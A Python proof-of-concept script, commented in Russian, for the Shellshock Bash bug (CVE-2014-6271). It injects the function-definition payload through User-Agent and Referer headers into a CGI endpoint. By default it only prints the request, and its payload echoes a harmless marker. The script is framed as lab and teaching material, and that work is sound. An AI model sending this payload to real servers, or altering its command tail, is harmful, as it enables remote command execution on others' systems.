#!/usr/bin/env python3
"""
Учебный PoC для CVE-2014-6271 (Shellshock).
По умолчанию работает в режиме эмуляции (dry-run) и НЕ отправляет запросы.
Полезная нагрузка безвредна: только вывод текстового маркера.
"""

import argparse
import requests

MARKER = "SHELLSHOCK_POC_7f3a9c"
# Классический вектор Shellshock: определение функции + "хвост" команд.
# Здесь "хвост" безвреден — просто echo маркера.
PAYLOAD = "() { :; }; echo; echo " + MARKER


def build_request(target: str):
    """Формируем запрос к условной уязвимой точке — CGI-скрипту."""
    url = target.rstrip("/") + "/cgi-bin/status.cgi"
    headers = {
        "User-Agent": PAYLOAD,   # станет переменной окружения HTTP_USER_AGENT
        "Referer": PAYLOAD,      # запасной вектор: HTTP_REFERER
    }
    return url, headers


def dry_run(target: str):
    """Эмуляция: показываем сформированный запрос, ничего не отправляя."""
    url, headers = build_request(target)
    print("[*] CVE-2014-6271 (Shellshock) — учебный PoC, режим эмуляции")
    print("[*] Запрос НЕ отправляется (dry-run). Сформированный запрос:")
    print(f"    GET {url} HTTP/1.1")
    for name, value in headers.items():
        print(f"    {name}: {value}")
    print("[+] Потенциальная атака: внедрение команд ОС через заголовки HTTP,")
    print("    которые CGI передаёт в окружение Bash (HTTP_USER_AGENT и др.).")
    print(f"[+] Признак успеха на уязвимом сервере: маркер {MARKER} в ответе.")


def check(target: str):
    """Опциональная отправка запроса (только на свой лабораторный стенд!)."""
    url, headers = build_request(target)
    print(f"[*] Отправка запроса на {url} ...")
    try:
        response = requests.get(url, headers=headers, timeout=5)
    except requests.RequestException as exc:
        print(f"[-] Ошибка запроса: {exc}")
        return

    if MARKER in response.text:
        print("[+] Потенциальная уязвимость обнаружена. Ответ сервера:")
        print(response.text[:200])  # первые 200 символов
    else:
        print("[-] Уязвимость не подтверждена. Код ответа:", response.status_code)


if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="PoC (эмуляция) CVE-2014-6271")
    parser.add_argument("--url", default="http://127.0.0.1:8000",
                        help="адрес лабораторного стенда (по умолчанию localhost)")
    parser.add_argument("--send", action="store_true",
                        help="реально отправить запрос (только на свой стенд)")
    args = parser.parse_args()

    if args.send:
        check(args.url)
    else:
        dry_run(args.url)